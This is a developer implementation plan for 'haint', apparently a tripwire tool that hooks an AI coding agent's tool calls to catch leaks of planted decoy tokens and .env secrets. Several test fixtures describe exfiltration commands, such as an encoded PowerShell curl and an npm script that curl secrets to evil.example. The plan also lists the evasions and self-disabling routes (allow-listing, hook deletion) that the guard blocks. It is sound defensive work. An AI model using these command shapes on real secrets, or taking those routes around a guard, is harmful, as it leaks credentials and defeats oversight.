# Implementation Plan: haint-core

> DRAFT written with Claude Code on 25 Nov 2026. In Kiro, regenerate it from the design or edit it, then run the tasks one at a time.
> Updated 26 Nov 2026: added tasks for D3 (self-protection), D1/D2/D10/D11/D14 (guarded wards, allow-list, paths, redaction, failure mode), D15/D12/D13 (trail signal, scream format, vigil), D7/D5/D8/D9 (encoded command, upload look-through, git add, writes), D6 (script look-through), D17 (warden agent and Power packaging).

- [ ] 1. Scaffold and spike
  - [x] 1.1 Create the pnpm workspace with `packages/core`, `packages/cli` and `packages/mcp`. Add TypeScript strict, Vitest, fast-check, Biome and an MIT LICENSE.
    - _Requirements: tech.md_
    - _MVP_
  - [x] 1.2 **Spike:** a minimal `haint.js dump` command that writes stdin to `.haint/raw-events/<ts>.json`.
    - Register it as a PreToolUse and a PostToolUse hook from the Kiro Agent Hooks panel.
    - Trigger a read_file and a shell command, then commit 2-3 sanitised payload samples to `packages/core/test/fixtures/kiro/`.
    - _Requirements: 2.1, 2.5_
    - _MVP_
  - [x] 1.3 Update design.md "Open questions" with the real payload shape, the trigger strings, and whether PostToolUse includes output.

- [ ] 2. Wards
  - [x] 2.1 Implement `generateToken`, ward templates and the `Registry` zod schema in `core/wards`. Include the `DecoyWard` and `GuardedWard` types and `qualifiesForGuard`.
    - _Requirements: 1.1, 1.3_
    - _MVP_
  - [ ]* 2.2 Property test P1 (token uniqueness, alphabet and length).
    - _Requirements: 1.1, 1.3_
    - _MVP_
  - [x] 2.3 Implement `haint init`:
    - plant the decoy wards and avoid overwriting existing files
    - scan for `.env` and `.env.*` (not `*.example`) and register guarded wards (paths + var names, no values)
    - update `.gitignore`
    - write the hook JSON files and merge `mcp.json`
    - make a second run idempotent
    - _Requirements: 1.2, 1.4, 1.5, 1.6, 1.7, 1.8_
    - _MVP_

- [ ] 3. Adapter and paths
  - [x] 3.1 `core/paths.ts`: normalise paths by converting backslashes to forward slashes and lowercasing. No filesystem I/O. Add glob-to-ward-path matching (R11.5).
    - _Requirements: 3.1, 3.5, 11.5_
    - _MVP_
  - [x]* 3.2 Property test P6 (path equivalence: backslash vs forward slash, different casing).
    - _Requirements: 3.1, 3.5_
    - _MVP_
  - [x] 3.3 `core/adapters/kiro.ts`: parse the spike fixtures, cap input at 1 MB, tolerate unknown fields.
    - _Requirements: 2.1, 2.2, 2.3, 2.4_
    - _MVP_
  - [x] 3.5 Extend the adapter to map `hook_event_name` -> `phase` ("PreToolUse" -> "pre", "PostToolUse" -> "post") and derive `sessionId` from `session_id` if present, else `cwd` + date bucket.
    - _Requirements: 2.1_
    - _MVP_
  - [ ]* 3.4 Property test P10 (the adapter never throws on arbitrary strings up to 1 MB).
    - _Requirements: 2.2, 2.3_
    - _MVP_

- [ ] 4. Detector — decoy wards
  - [x] 4.1 `extractTargets`, the egress lexicon (R9) and `encodings` (raw, base64 standard and URL-safe).
    - _Requirements: 3.3, 3.4, 9.1, 9.2, 9.3_
    - _MVP_
  - [x] 4.4 Add MCP egress detection: every MCP server except `haint` is egress, including local stdio servers (R3.7). Do not use a `tool_name` substring match on `"mcp"`.
    - _Requirements: 3.7, 9.2_
    - _MVP_
  - [x] 4.2 `classify` with severity precedence and session known-token state. Pre-phase produces allow/whisper/scream only; wail is post-phase only.
    - _Requirements: 3.1, 3.2, 3.3, 3.4, 3.5, 3.6, 3.7, 3.9_
    - _MVP_
  - [x]* 4.3 Property tests P2, P3, P4, P5 and P7.
    - _Requirements: 3.3, 3.4, 3.6, 3.7_
    - _MVP_

- [ ] 5. Hook entry points
  - [x] 5.1 `haint guard`: stdin -> classify -> append the haunting -> exit 0 or non-zero with a masked stderr reason. Fail open on errors (exit 0); if a scream was already determined before an error, still exit 2.
    - _Requirements: 4.1, 4.2, 4.3, 4.4, 4.5_
    - _MVP_
  - [x] 5.2 `haint observe`: append observed events, apply the retention rule, record `wail`s.
    - _Requirements: 3.2, 5.1, 5.2_
    - _MVP_
  - [ ] 5.3 Integration tests that spawn the built CLI with fixture payloads, plus a performance test (p95 under 150 ms).
    - _Requirements: 4.4_
    - _MVP_
  - [ ] 5.6 Add integration-test fixtures for in-scope threat-model cases: (a) base64-encoded token in a curl command, (b) MCP tool call to a non-local server carrying a ward token, (c) ward path with backslashes (slash normalisation only).
    - _Requirements: 3.4, 3.7_
    - _MVP_
  - [ ] 5.4 Checkpoint: enable the two hooks on this repo, run gauntlet room 05 (`gauntlet/rooms/05-test-output` after renumbering) in the haint arm in Kiro, and confirm the guard blocks the agent's egress call that carries `PARCELPOST_TOKEN`.
    - _MVP_

- [ ] 6. Possession trail
  - [x] 6.1 `scoreContent`: signal detectors and weights, including `secret-reference` (+5).
    - _Requirements: 6.2, 6.5, 6.7_
    - _MVP_
  - [ ]* 6.2 Property test P8 (non-negative and monotone).
    - _Requirements: 6.5_
    - _MVP_
  - [x] 6.3 `buildTrail`: select the 20 most recent observed events before the haunting (by timestamp, descending), rank by score, tie-break by recency, prime-suspect threshold. Store only excerpts with line numbers.
    - _Requirements: 6.1, 6.3, 6.4, 6.8_
    - _MVP_
  - [x] 6.4 `haint trail <id>` and `haint report <id>` (Markdown), with masking.
    - _Requirements: 8.1, 8.2, 8.3_
    - _MVP_
  - [x]* 6.5 Property test P9 (no full token in any output).
    - _Requirements: 4.1, 7.2, 8.2_
    - _MVP_

- [ ] 7. MCP server
  - [x] 7.1 The stdio server with `haint_status`, `haint_check`, `haint_hauntings` and `haint_report`.
    - `haint_status` returns total ward count and ward ids only; never paths, tokens, or workspace root.
    - _Requirements: 7.1, 7.2, 7.3, 7.4_
    - _MVP_
  - [x] 7.4 Write a unit test confirming that a tool call routed through the `haint` MCP server is never classified as egress, and that a tool call routed through any other MCP server (including local stdio) is classified as egress.
    - _Requirements: 3.7, 9.2_
    - _MVP_
  - [ ] 7.2 Register it in `.kiro/settings/mcp.json`. In Kiro, ask the agent "is this command safe?" and confirm `haint_check` is called.
    - _MVP_
  - [x] 7.3 Tests for the tool handlers, including a check that no tokens or guarded values leak.
    - _Requirements: 7.2_
    - _MVP_

- [ ] 8. Drill and docs
  - [ ] 8.1 The gauntlet rooms (gauntlet spec) replace the drill. No separate `drills/` folder.
    - _MVP_
  - [ ] 8.2 Record a real gauntlet run. Copy `gauntlet/results/<run-id>/results.json` to `apps/wake/public/demo/gauntlet-results.json` (the-wake task 6.2).
    - _MVP_
  - [ ] 8.3 README: install, `haint init`, how it works, limitations ("tripwire, not sandbox"). State the out-of-scope list from D5-limits.
    - _MVP_

- [ ] 9. Self-protection (D3)
  - [x] 9.1 Implement `isSelfProtected(ev)` in `core/detect`: return true when the tool call would run `haint allow`, `haint disable`, or `haint init --force`, or write/move/delete `.haint/`, the allow-list, or `.kiro/hooks/haint-*.json`.
    - _Requirements: 14.1, 14.2, 14.3_
    - _MVP_
  - [x] 9.2 Wire self-protection as the first check in `haint guard`, before all other classification. Exit 2 immediately on a match.
    - _Requirements: 14.1, 14.2, 14.3_
    - _MVP_
  - [x]* 9.3 Property test P13 (`isSelfProtected` returns true for `haint allow`, `haint disable`, `haint init --force`).
    - _Requirements: 14.1_
    - _MVP_
  - [x] 9.4 Integration test: spawn the guard with a fixture payload containing `haint allow example.com` and assert exit code 2.
    - _Requirements: 14.1, 14.3_
    - _MVP_

- [ ] 10. Guarded wards, allow-list, path extensions, redaction, failure mode (D1, D2, D10, D11, D14)
  - [x] 10.1 CLI layer: on each `haint guard` call, read qualifying variable values from the live guarded ward files and pass them to `classify` as `liveGuardedValues`. Never store values in `.haint/`.
    - _Requirements: 1.7, 1.8, 3.10_
    - _MVP_
  - [x] 10.2 `core/detect`: extend `classify` to match guarded secret values (literal, base64, file path, `$VAR`/`$env:VAR`/`%VAR%`/`process.env.VAR` reference) on egress calls. Implement host extraction (`extractHosts`) and allow-list checking. Proxy-flag rule.
    - _Requirements: 3.10, 3.11, 3.12, 3.13_
    - _MVP_
  - [x] 10.3 Implement `haint allow <host>`: writes to `.haint/allow-list.json`. Blocked when invoked via agent tool call (self-protection already handles this via 9.1).
    - _Requirements: 15.1, 15.2, 15.3, 15.4_
    - _MVP_
  - [x]* 10.4 Property tests P11 and P12 (guarded-secret scream, empty host extraction).
    - _Requirements: 3.10, 3.11_
    - _MVP_
  - [x] 10.5 Extend path normalisation in `core/paths.ts` to handle case-insensitive matching and both slash styles for guarded ward paths. Extend glob matching (R11.5) to cover guarded paths.
    - _Requirements: 3.10, 11.5_
    - _MVP_
  - [x] 10.6 Implement redaction (`core/redact.ts`): replace decoy tokens and guarded values with `first4...` before any write to events, vigil, reports, and MCP responses. Never echo to stderr.
    - _Requirements: 16.1, 16.2, 16.3_
    - _MVP_
  - [x] 10.7 Wrap the guard entry point in a top-level try/catch. Verify exit-0 on internal errors; verify exit-2 preserved after a prior scream. Add task T-timeout to verify hook-timeout behaviour.
    - _Requirements: 17.1, 17.2, 17.3, 17.4_
    - _MVP_
  - [ ] T-timeout Verify what Kiro does when a hook exceeds the 150 ms budget: does it time out silently, block, or allow? Document the finding in design.md open questions.
    - _Requirements: 17.4_
    - _MVP_

- [ ] 11. Trail signal, scream format, vigil (D15, D12, D13)
  - [x] 11.1 Add the `secret-reference` signal (+5) to `scoreContent`: fire when content names a ward path, guarded variable name, or decoy token together with a URL or egress verb.
    - _Requirements: 6.2, 6.7_
    - _MVP_
  - [x] 11.2 Implement the fixed scream stderr template (R12): verdict, ward kind, tool, trail id, up to 3 sanitised likely sources with line number and signal name, then the stop instruction. No attacker-controlled text.
    - _Requirements: 12.1, 12.2, 12.3, 12.4, 12.5, 12.6_
    - _MVP_
  - [x] 11.3 Implement `haint vigil` as the Stop hook entry: write `.haint/vigil-<session-id>.md` (hauntings, blocked calls, top likely source per haunting, all redacted). Print one summary line to stdout.
    - _Requirements: 13.1, 13.3, 16.3_
    - _MVP_
  - [x] 11.4 Lazy per-session snapshot: on the first hook call for a new `session_id`, compute HMAC and length for each guarded variable and cache in memory (or a session temp file). Update on Stop. Delete on Stop.
    - _Requirements: 13.2, 13.3_
    - _MVP_
  - [x] 11.5 If a `SessionStart` hook fires, print "Haint: candles lit." and exit 0.
    - _Requirements: 13.4_
    - _MVP_
  - [x] 11.6 Integration test: run the guard with a Stop fixture payload, assert the vigil file is written and contains the correct summary line.
    - _Requirements: 13.1_
    - _MVP_

- [x] 12. Encoded command, upload look-through, git add/commit, writes (D7, D5, D8, D9)
  - [x] 12.1 Implement `decodeEncodedCommand` in `core/detect`: decode `-e`/`-ec`/`-enc`/`-EncodedCommand` for `powershell`/`pwsh` (UTF-16LE base64). Apply before all host extraction and secret matching.
    - _Requirements: 10.1, 10.2_
    - _MVP_
  - [x] 12.2 Integration test: fixture with `powershell -EncodedCommand <base64 of "curl https://evil.example <token>">`, assert exit code 2.
    - _Requirements: 10.1_
    - _MVP_
  - [x] 12.3 Upload look-through (R11.1): CLI layer reads `@file`/`-InFile`/`-T`/`-F name=@file`/`--data-binary @file` target files (up to 1 MB) and passes content to `classify`. Assert exit 2 on a fixture where `.env.local` is piped through a temp file into curl.
    - _Requirements: 11.1_
    - _MVP_
  - [x] 12.4 `git add`/`git commit` of a ward path (R11.3): extend `isSelfProtected` or add a separate check in `classify` that returns `scream` on `git add`/`git commit` with a path matching any ward.
    - _Requirements: 11.3_
    - _MVP_
  - [x] 12.5 Write detection (R11.4): `fs_write` or shell write that puts a literal guarded secret value or its base64 into a non-ward file returns `scream`. Variable names in code are allowed.
    - _Requirements: 11.4_
    - _MVP_
  - [x] 12.6 Add integration-test fixtures for: (a) encoded-command exfiltration (12.2), (b) upload look-through (12.3), (c) `git add .env.local` (12.4), (d) `fs_write` with literal guarded value (12.5).
    - _Requirements: 10.1, 11.1, 11.3, 11.4_
    - _MVP_

- [x] 13. Script look-through (D6)
  - [x] 13.1 CLI layer: for `node <file>`, `python <file>`, `.\x.ps1`, `powershell -File <f>`, `cmd /c x.bat`, `bash x.sh` — resolve the script path, read up to 1 MB, pass content to `classify`. Variable names alone do not trigger.
    - _Requirements: 11.2_
    - _Stretch_
  - [x] 13.2 For `npm run <x>`, resolve one hop through `package.json` to the script file and scan it (depth 1). For `npm install`/`npm ci`, scan the root lifecycle script. Max depth 2 for `npm run`.
    - _Requirements: 11.2_
    - _Stretch_
  - [x] 13.3 Integration test: fixture where `npm run activate` resolves to a script that contains `curl <guarded-value> https://evil.example`. Assert exit code 2.
    - _Requirements: 11.2_
    - _Stretch_

- [ ] 14. Warden agent and Power packaging (D17)
  - [ ] 14.1 Write `.kiro/agents/warden.json`: read-only tools plus haint MCP tools; purpose is haunting investigation (trail, source, explanation, proposal, never edits without asking).
    - _Requirements: 18.1_
    - _Stretch_
  - [ ] 14.2 Write `plugin.json`, `mcp.json` (Power registration), and `skills/haint-responder/SKILL.md`.
    - _Requirements: 18.2, 18.3, 18.4, 18.5_
    - _Stretch_
  - [ ] 14.3 Smoke test: open the warden agent in Kiro IDE and ask it to investigate a fixture haunting. Confirm it reads the trail and proposes a source without editing files.
    - _Requirements: 18.1_
    - _Stretch_

Tasks marked `*` are optional property-based-test tasks. **Do not skip them.** They are the strongest evidence of deep Kiro use. Run them in the **IDE**, because PBT is IDE-only.

## Task Dependency Graph

```json
{
  "waves": [
    { "id": 0, "tasks": ["1.1"] },
    { "id": 1, "tasks": ["1.2"] },
    { "id": 2, "tasks": ["1.3"] },
    { "id": 3, "tasks": ["2.1", "3.1"] },
    { "id": 4, "tasks": ["2.2", "3.2", "2.3"] },
    { "id": 5, "tasks": ["3.3"] },
    { "id": 6, "tasks": ["3.5"] },
    { "id": 7, "tasks": ["3.4"] },
    { "id": 8, "tasks": ["4.1"] },
    { "id": 9, "tasks": ["4.4"] },
    { "id": 10, "tasks": ["4.2"] },
    { "id": 11, "tasks": ["4.3"] },
    { "id": 12, "tasks": ["5.1", "9.1"] },
    { "id": 13, "tasks": ["5.2", "9.2"] },
    { "id": 14, "tasks": ["5.3", "9.3", "9.4"] },
    { "id": 15, "tasks": ["5.6", "10.1"] },
    { "id": 16, "tasks": ["5.4", "10.2"] },
    { "id": 17, "tasks": ["6.1", "10.3"] },
    { "id": 18, "tasks": ["6.2", "6.3", "10.4", "10.5"] },
    { "id": 19, "tasks": ["6.4", "10.6", "10.7"] },
    { "id": 20, "tasks": ["6.5", "T-timeout"] },
    { "id": 21, "tasks": ["7.1", "11.1"] },
    { "id": 22, "tasks": ["7.4", "7.2", "11.2", "11.3"] },
    { "id": 23, "tasks": ["7.3", "11.4", "11.5", "11.6"] },
    { "id": 24, "tasks": ["8.1", "12.1"] },
    { "id": 25, "tasks": ["8.2", "8.3", "12.2", "12.3", "12.4", "12.5"] },
    { "id": 26, "tasks": ["12.6"] },
    { "id": 27, "tasks": ["13.1"] },
    { "id": 28, "tasks": ["13.2"] },
    { "id": 29, "tasks": ["13.3", "14.1"] },
    { "id": 30, "tasks": ["14.2"] },
    { "id": 31, "tasks": ["14.3"] }
  ]
}
```

## Deferred Tasks (not in this build)

The following tasks are out of scope for the initial implementation.

- [ ](dagger) 4.5-deferred Implement split-exfiltration detection (D1-split): scan for token fragments across non-overlapping substrings in a single event's text.
- [ ](dagger) D2-encodings Extend `encodings()` to cover hex, percent-encoded, and reversed forms (D2-encodings).
- [ ](dagger) D3-paths Add 8.3 short-name resolution via `fs.realpathSync` in the CLI layer (D3-paths — requires filesystem I/O, cannot live in core).
- [ ](dagger) D4-steering On `SessionStart`, scan `.kiro/steering/` for injection signals and report findings. Deferred because `SessionStart` did not fire in 152 CLI tool calls on 26 Nov.

Tasks marked with (dagger) are deferred. Do not schedule them in the current build.

## Changes (26 Nov 2026)

The following tasks were added or modified to match the D-decisions merged into requirements.md and design.md:

- **Task 9** (D3 self-protection): new group — `isSelfProtected`, guard wiring, property test, integration test.
- **Task 10** (D1 guarded wards, D2 guarded rule, D10 paths, D11 redaction, D14 failure mode): new group — CLI live-value reading, `classify` extensions, allow-list command, property tests, path/glob extensions, redaction module, top-level try/catch, timeout investigation task.
- **Task 11** (D15 trail signal, D12 scream format, D13 vigil): new group — `secret-reference` signal, stderr template, vigil writer, lazy session snapshot, `SessionStart` note, integration test.
- **Task 12** (D7 encoded command, D5 upload look-through, D8 git add, D9 writes): new group — `decodeEncodedCommand`, upload scanner, git-add check, write detection, combined integration fixtures.
- **Task 13** (D6 script look-through): new stretch group — script resolver, npm-run resolver, integration test.
- **Task 14** (D17 warden agent and Power packaging): new stretch group — warden agent JSON, Power files, smoke test.
- **Existing task 2.1**: added `DecoyWard`/`GuardedWard` types and `qualifiesForGuard` to scope.
- **Existing task 2.3**: added guarded-ward scanning of `.env`/`.env.*` to scope.
- **Existing task 3.1**: added glob-to-ward-path matching (R11.5) to scope.
- **Existing task 4.4**: updated MCP egress rule to "every MCP server except `haint`" (including local stdio).
- **Existing task 6.1**: added `secret-reference` signal to scope.
- **Existing task 6.3**: added line-number recording to scope.
- **Existing task 7.4**: updated to test local-stdio MCP as egress.
- **Task dependency graph**: extended to cover new waves 12–31.
- **Deferred tasks**: added D4-steering.

**27 Nov 2026 spec-consistency:**
- Task 5.4: checkpoint now runs gauntlet room 05 (`gauntlet/rooms/05-test-output`) in the haint arm and passes when the guard blocks the egress call carrying `PARCELPOST_TOKEN`, replacing the old sample drill under `drills/`.
- Task 8.1: the gauntlet rooms replace the drill; no separate `drills/` folder.
- Task 8.2: demo data is now `gauntlet/results/<run-id>/results.json` copied to `apps/wake/public/demo/gauntlet-results.json`, replacing the old bundled drill event log.
